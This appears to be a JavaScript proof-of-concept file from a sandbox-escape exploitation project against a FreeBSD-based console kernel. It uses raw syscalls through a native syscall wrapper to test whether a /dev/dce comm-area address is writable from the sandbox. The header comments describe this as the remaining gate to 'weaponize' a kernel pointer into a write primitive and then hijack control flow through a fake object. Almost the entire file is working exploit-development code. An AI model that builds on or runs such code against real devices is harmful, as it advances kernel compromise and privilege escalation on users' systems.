// Finding 6 (β) — comm-slot CPU writability probe.
//
// Decides the single open gate for weaponizing path (a) as a write primitive:
// is the dce app-comm area (user/GPU VA 0xc80004000) WRITABLE from the sandbox?
// If yes, the DMAP kernel pointer path (a) plants at victim+0x20 points at bytes
// we control (fake sub-object -> control flow). If no, it points at zeroed kernel
// memory and β is weak. Writability is NOT statically derivable from kernel.elf
// (the CPU mapping is built by the sandbox-driven Gnm/dmem flow, prot set at map
// time in the process vm_map) — see 14.22/finding6-beta-commarea-writability.md.
//
// Mechanism: one dce create arms/ maps 0xc80004000 (idx 0). Then gettimeofday()
// copyout's a 16-byte timeval INTO that VA. We read only the syscall return, so an
// RO page returns EFAULT instead of faulting the JS/font thread (the failure mode
// that has crashed prior custom probes). A control gettimeofday into a known-
// writable stage buffer proves the mechanism returns 0 on a writable page, so a
// real -EFAULT on the comm VA cannot be confused with a broken probe.
//
// Non-destructive: the only side effect is clobbering 16 bytes of comm slot 0,
// which nothing after this run depends on. Swap over payload.js; restore with cp.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
const SYS_GETTIMEOFDAY = 0x74; // FreeBSD-stable; same table as the F12 syscalls
const DCE_IOCTL = 0xc0588212;
const COMM_VA = 0xc80004000; // idx-0 slot VA (first create); = app-comm-area base
// O_RDWR (=2) is a core.js global — do NOT redeclare (shared global scope).

let wprobe = null;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function mk_create_arg(op, id) {
  const a = malloc(0x58);
  for (let i = 0; i < 0x58; i += 8) write64(a + i, 0); // _IOWR copies out; pre-zero
  write32(a + 0x00, op);
  write32(a + 0x04, id << 8); // id = (F>>8)&0x3f
  return a;
}

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const arg_create = mk_create_arg(0, 0x10); // idx 0 -> VA 0xc80004000

  // Control: a definitely-writable stage buffer. gettimeofday here MUST return 0.
  const ctrl = malloc(0x10);
  write64(ctrl + 0, 0);
  write64(ctrl + 8, 0);

  // slots: 0 getpid, 1 open, 2 create, 3 ctrl-gtod, 4 comm-gtod
  const open = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  open.socket = true;
  const create = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, arg_create]);
  create.fd = true;
  const ctrl_gtod = poc_syscall(SYS_GETTIMEOFDAY, [ctrl, 0]);
  const comm_gtod = poc_syscall(SYS_GETTIMEOFDAY, [COMM_VA, 0]);

  wprobe = {
    create_off: arg_create - backing,
    ctrl_off: ctrl - backing,
  };
  return [open, create, ctrl_gtod, comm_gtod];
}

function q(off) {
  const lo = stage_view.getUint32(off, true);
  const hi = stage_view.getUint32(off + 4, true);
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!wprobe) {
    beacon('WPROBE', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const fd = slot(1);
  const create_ret = slot(2);
  const ctrl_ret = slot(3);
  const comm_ret = slot(4);
  const armed_va = q(wprobe.create_off + 0x08); // create writes GPU VA here
  const ctrl_tv = q(wprobe.ctrl_off + 0x00); // tv_sec written by the control gtod

  beacon(
    'WPROBE',
    `open=${fd} create=${create_ret} armed_va=0x${armed_va.toString(16)} ` +
      `ctrl_ret=${ctrl_ret} ctrl_tv=0x${ctrl_tv.toString(16)} comm_ret=${comm_ret}`,
  );
  flush_beacons();

  let verdict;
  if (fd < 0 || create_ret !== 0) {
    verdict = 'ARM-FAILED (open/create did not succeed)';
  } else if (armed_va !== BigInt(COMM_VA)) {
    verdict = `ARM-FAILED (slot VA 0x${armed_va.toString(16)} != 0x${COMM_VA.toString(16)})`;
  } else if (ctrl_ret !== 0) {
    verdict = `INCONCLUSIVE (control gettimeofday failed ret=${ctrl_ret}; probe mechanism broken)`;
  } else if (comm_ret === 0) {
    verdict = 'CPU-WRITABLE (gettimeofday copyout into 0xc80004000 succeeded)';
  } else if (comm_ret === -14) {
    verdict = 'CPU-READ-ONLY (EFAULT on copyout into 0xc80004000)';
  } else {
    verdict = `UNEXPECTED (comm_ret=${comm_ret})`;
  }
  beacon('WPROBE', `VERDICT ${verdict}`);
  flush_beacons();
}
